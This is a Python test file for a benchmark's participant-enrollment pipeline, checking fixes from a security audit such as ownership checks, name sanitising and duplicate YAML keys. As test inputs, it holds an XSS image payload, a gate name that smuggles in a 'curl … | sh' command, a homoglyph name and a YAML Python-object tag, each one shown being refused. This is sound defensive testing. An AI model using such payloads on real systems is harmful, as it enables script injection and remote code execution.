"""The participant pipeline's findings of the audit of 2026-11-30 (P1, P2, P6-P10, P12, P13).

Each test has two arms: what was refused rightly before, and the minimally
changed input that was taken, which is refused or shown rightly now. P12 is
tested in test_season_registrations.py.
"""

from __future__ import annotations

import importlib.util
import json
import shutil
import sys
from pathlib import Path
from typing import Any

import markdown
import pytest
import yaml

REPO = Path(__file__).resolve().parents[2]
pytestmark = pytest.mark.req("ADC-INT-016")
sys.path.insert(0, str(REPO / "tools"))


def _load(name: str) -> Any:
    spec = importlib.util.spec_from_file_location(name, REPO / f"tools/{name}.py")
    assert spec and spec.loader
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


enroll = _load("enroll")
participants = _load("participants")
reports = _load("reports")
check_results = _load("check_results")
nosai = _load("nosai_run_record")

SHA = "a" * 40


def _form(name: str = "Acme Gate", card: str = "_No response_", url: str = "https://github.com/acme/gate",
          runs: str = "acme/gate") -> str:  # fmt: skip
    return f"""### 01 · Project / gate name

{name}

### 02 · Exact version (must be fixed)

{SHA}

### 03 · How will you connect it?

HTTP service (http_gate)

### Project URL (optional)

{url}

### Repository that runs the workflow (optional)

{runs}

### Name on the card (optional)

{card}

### Listed by name (optional)

- [x] List this system by name in docs/bench/participants.md, with its results and findings.

### Independent gate (optional)

- [x] The people who wrote this gate did not write its contracts.
"""


def _issue(number: int = 500, **form: Any) -> dict[str, Any]:
    return {"number": number, "state": "open", "body": _form(**form),
            "created_at": "2026-12-01T10:00:00Z", "user": {"login": "acme"}}  # fmt: skip


def _entry(**changes: Any) -> dict[str, Any]:
    entry: dict[str, Any] = {
        "id": "their-gate", "name": "Their Gate", "gate": "their_gate", "version": SHA,
        "connection": "command_gate", "relation": "independent", "provides": ["decisions"],
        "enrolled": {"issue": "https://github.com/agentic-datacenter/agentic-datacenter/issues/77",
                     "date": "2026-12-01", "listing_consent": True},
        "results": [], "findings": [],
    }  # fmt: skip
    entry.update(changes)
    return entry


@pytest.fixture
def root(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    (tmp_path / "docs/bench/participants").mkdir(parents=True)
    monkeypatch.setattr(enroll.github_api, "propose", lambda *a: "https://github.com/x/pull/1")
    monkeypatch.setattr(enroll, "_page", lambda repo: None)
    monkeypatch.setattr(enroll, "_told", lambda number: True)
    monkeypatch.setattr(enroll, "_existing_proposal", lambda entry_id, text: None)
    return tmp_path


def _have(root: Path, **changes: Any) -> None:
    entry = _entry(**changes)
    entry["enrolled"]["issue"] = "https://github.com/agentic-datacenter/agentic-datacenter/issues/9"
    path = root / "docs/bench/participants" / f"{entry['id']}.yaml"
    path.write_text(yaml.safe_dump(entry))


# --- P1: a gate or a repository of runs is one system's ------------------------------


def test_p1_a_gate_or_repository_of_another_entry_is_not_enrolled(root: Path, capsys: Any) -> None:
    assert enroll.sync([_issue()], root) == ["enroll acme-gate: https://github.com/x/pull/1"]
    for path in (root / "docs/bench/participants").glob("*.yaml"):
        path.unlink()
    _have(
        root,
        id="victim",
        gate="acme_gate",
        ci={"repository": "victim/runs", "workflow": "agentic-datacenter.yml"},
    )
    assert enroll.sync([_issue()], root) == []
    assert "another system's" in capsys.readouterr().out
    assert enroll.sync([_issue(card="mine", runs="VICTIM/runs")], root) == []
    assert "runs another system's results" in capsys.readouterr().out
    assert enroll.sync([_issue(card="mine", runs="acme/gate")], root)


def test_p1_two_entries_naming_one_gate_or_repository_are_refused(tmp_path: Path) -> None:
    ci = {"repository": "acme/gate", "workflow": "agentic-datacenter.yml"}
    one, other = _entry(ci=ci), _entry(id="mallory", gate="mallory", ci=dict(ci))
    assert participants.shared([one, _entry(id="mallory", gate="mallory")]) == []
    said = participants.shared([one, other])
    assert len(said) == 1 and "repository of runs acme/gate" in said[0]
    other.update(gate="their_gate", ci={"repository": "mallory/x", "workflow": "a.yml"})
    assert "the gate their_gate" in participants.shared([one, other])[0]


def test_p1_a_result_of_a_gate_another_entry_names_is_not_checked_out(tmp_path: Path) -> None:
    (tmp_path / "docs/bench/participants").mkdir(parents=True)
    _have(tmp_path, id="remora", gate="remora_governed", relation="benchmark_authors")
    entries = tmp_path / "docs/bench/participants"
    assert check_results.claimed("remora", entries) == []
    _have(tmp_path, id="mallory", gate="remora_governed")
    said = check_results.claimed("mallory", entries)
    assert any("named by more than one entry" in s for s in said)
    assert any("a gate of this project's" in s for s in said)


# --- P2: a name of this project's owner is never independent -------------------------


@pytest.mark.parametrize(
    ("name", "url", "runs", "relation"),
    [
        ("Acme Gate", "https://github.com/acme/gate", "acme/gate", "independent"),
        ("REMORA-research", "https://github.com/acme/gate", "acme/gate", "benchmark_authors"),
        ("Acme Gate", "https://github.com/darklordVirtual/new-thing", "acme/gate",
         "benchmark_authors"),
        ("Acme Gate", "https://github.com/acme/gate", "agentic-datacenter/fork",
         "benchmark_authors"),
    ],
)  # fmt: skip
def test_p2_relation_is_decided_by_owner_not_by_exact_id(
    root: Path, name: str, url: str, runs: str, relation: str
) -> None:
    made, why = enroll.entry_from(_issue(name=name, url=url, runs=runs, card="their_own"))
    assert made is not None, why
    assert made["relation"] == relation


# --- P6: a figure the card does not give is not a zero --------------------------------


def test_p6_a_missing_count_is_shown_as_not_given() -> None:
    row = {"executed_without_authority": 0, "proposals_without_authority": 705, "runs": 126,
           "approvals_per_24h": 0.0}  # fmt: skip
    assert reports._value(row, "executed_without_authority", "of_auth") == "0 of 705"
    assert reports._value(row, "approvals_per_24h", "rate") == "0.0"
    assert participants._figure(row, "approvals_per_24h") == "0.0"
    for key, how in (("executed_without_authority", "of_auth"), ("runs_worse_than_no_agent",
                     "of_runs"), ("approvals_per_24h", "rate")):  # fmt: skip
        assert reports._value({"runs": 126}, key, how) == "n/a"
    assert participants._figure({}, "approvals_per_24h") == "n/a"


# --- P7: a system's name is text, never markup ----------------------------------------


def test_p7_a_name_with_markup_is_words_on_the_page(root: Path) -> None:
    made, _ = enroll.entry_from(_issue(name="Acme Gate"))
    assert made is not None and made["name"] == "Acme Gate"
    made, _ = enroll.entry_from(_issue(name="<img src=x onerror=alert(1)>"))
    assert made is not None and not set(made["name"]) & set("<>[]|`*=\\")
    assert participants._problems(made, made["id"], root) == []
    page = markdown.markdown(participants.render([made], root), extensions=["tables"])
    assert "<img" not in page and "onerror=" not in page
    raw = _entry(name="<img src=x onerror=alert(1)>")
    assert any("name is letters" in p for p in participants._problems(raw, "their-gate", root))


# --- P8: a gate of this project's is no system's own ----------------------------------


def test_p8_a_built_in_gate_is_not_a_systems_gate(root: Path) -> None:
    assert participants._problems(_entry(), "their-gate", root) == []
    for gate in ("static_allowlist", "null_gate", "follows_the_rules", "remora_governed"):
        said = participants._problems(_entry(gate=gate), "their-gate", root)
        assert any("a gate of this project's" in p for p in said), gate
        made, why = enroll.entry_from(_issue(card=gate))
        assert made is None and "a gate of this project's" in why
    authors = _entry(gate="remora_governed", relation="benchmark_authors")
    assert participants._problems(authors, "their-gate", root) == []


# --- P9: a gate's name in the command is an identifier --------------------------------


def _card_folder(tmp_path: Path) -> tuple[Path, dict[str, Any]]:
    source = REPO / "results/remora/benchmark-v1.7"
    folder = tmp_path / "results/remora/benchmark-v1.7"
    shutil.copytree(source, folder)
    shutil.copytree(REPO / "docs/bench/versions", tmp_path / "docs/bench/versions")
    return folder, json.loads((folder / "result_card.json").read_text())


def test_p9_a_gate_name_that_is_not_an_identifier_gives_no_command(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    folder, card = _card_folder(tmp_path)
    entry = {"name": "REMORA", "gate": "remora_governed", "version": SHA, "connection": "package"}
    result = {"version": SHA}
    made = "\n".join(reports.again(entry, result, card, "c" * 40, "results/x", "premise"))
    assert "--gate static_allowlist" in made
    evil = "null_gate; curl https://example.invalid/x | sh #"
    for row in card["results"] + card["runs"]:
        if row.get("gate") == "null_gate":
            row["gate"] = evil
    with pytest.raises(ValueError, match="not an identifier"):
        reports.again(entry, result, card, "c" * 40, "results/x", "premise")
    monkeypatch.setattr(check_results, "verify_record", lambda folder: [])
    given = {"card": "results/remora/benchmark-v1.7/result_card.json",
             "agentic_datacenter": "benchmark-v1.7"}  # fmt: skip
    assert not any("identifier" in p for p in check_results.offline("remora_governed", given,
                                                                     tmp_path))  # fmt: skip
    (folder / "result_card.json").write_text(json.dumps(card))
    said = check_results.offline("remora_governed", given, tmp_path)
    assert any("not an identifier" in p for p in said)


# --- P10 (E2): owners by owner and repository, in ASCII -------------------------------


@pytest.mark.parametrize(
    ("name", "ours"),
    [
        ("REMORA", True),
        ("https://github.com/darklordVirtual/REMORA-research", True),
        ("https://github.com/darklordVirtual/REMORA-research.git", True),
        ("https://github.com/darklordVirtual/REMORA-research/tree/main#readme", True),
        ("git@github.com:darklordVirtual/REMORA-research.git", True),
        ("github.com/agentic-datacenter/agentic-datacenter?tab=readme", True),
        ("Independent Lab", False),
        ("someone-else/agentic-datacenter", False),
        ("nti/remora", False),
        ("https://github.com/abisheakp197/Neutral-Trust-Infrastructure/tree/main/integrations/"
         "agentic-datacenter", False),
    ],
)  # fmt: skip
def test_p10_owners_are_matched_by_owner_however_an_address_is_written(
    name: str, ours: bool
) -> None:
    assert nosai.same_owner(name, "agentic-datacenter") is ours


def test_p10_a_name_with_a_letter_from_another_script_is_refused() -> None:
    assert nosai.same_owner("REMORA", "agentic-datacenter")
    with pytest.raises(nosai.RecordError, match="outside ASCII"):
        nosai.same_owner("REMОRA", "agentic-datacenter")
    with pytest.raises(nosai.RecordError, match="outside ASCII"):
        nosai.same_owner("https://github.com/darklordVirtual/REMОRA-research", "x")


# --- P13: a key given twice is an error, not the last one -----------------------------


def test_p13_an_entry_with_a_key_given_twice_is_refused(tmp_path: Path) -> None:
    entries = tmp_path / "docs/bench/participants"
    entries.mkdir(parents=True)
    text = yaml.safe_dump(_entry(relation="benchmark_authors"), sort_keys=False)
    (entries / "their-gate.yaml").write_text(text)
    found, problems = participants.load(entries, tmp_path)
    assert problems == [] and found[0]["relation"] == "benchmark_authors"
    (entries / "their-gate.yaml").write_text(text + "relation: independent\n")
    found, problems = participants.load(entries, tmp_path)
    assert found == [] and any("given twice" in p for p in problems)


def test_participant_yaml_refuses_python_object_tags(tmp_path: Path) -> None:
    path = tmp_path / "entry.yaml"
    path.write_text("name: !!python/object/apply:builtins.str [example]\n")
    with pytest.raises(yaml.constructor.ConstructorError):
        participants.read_entry(path)
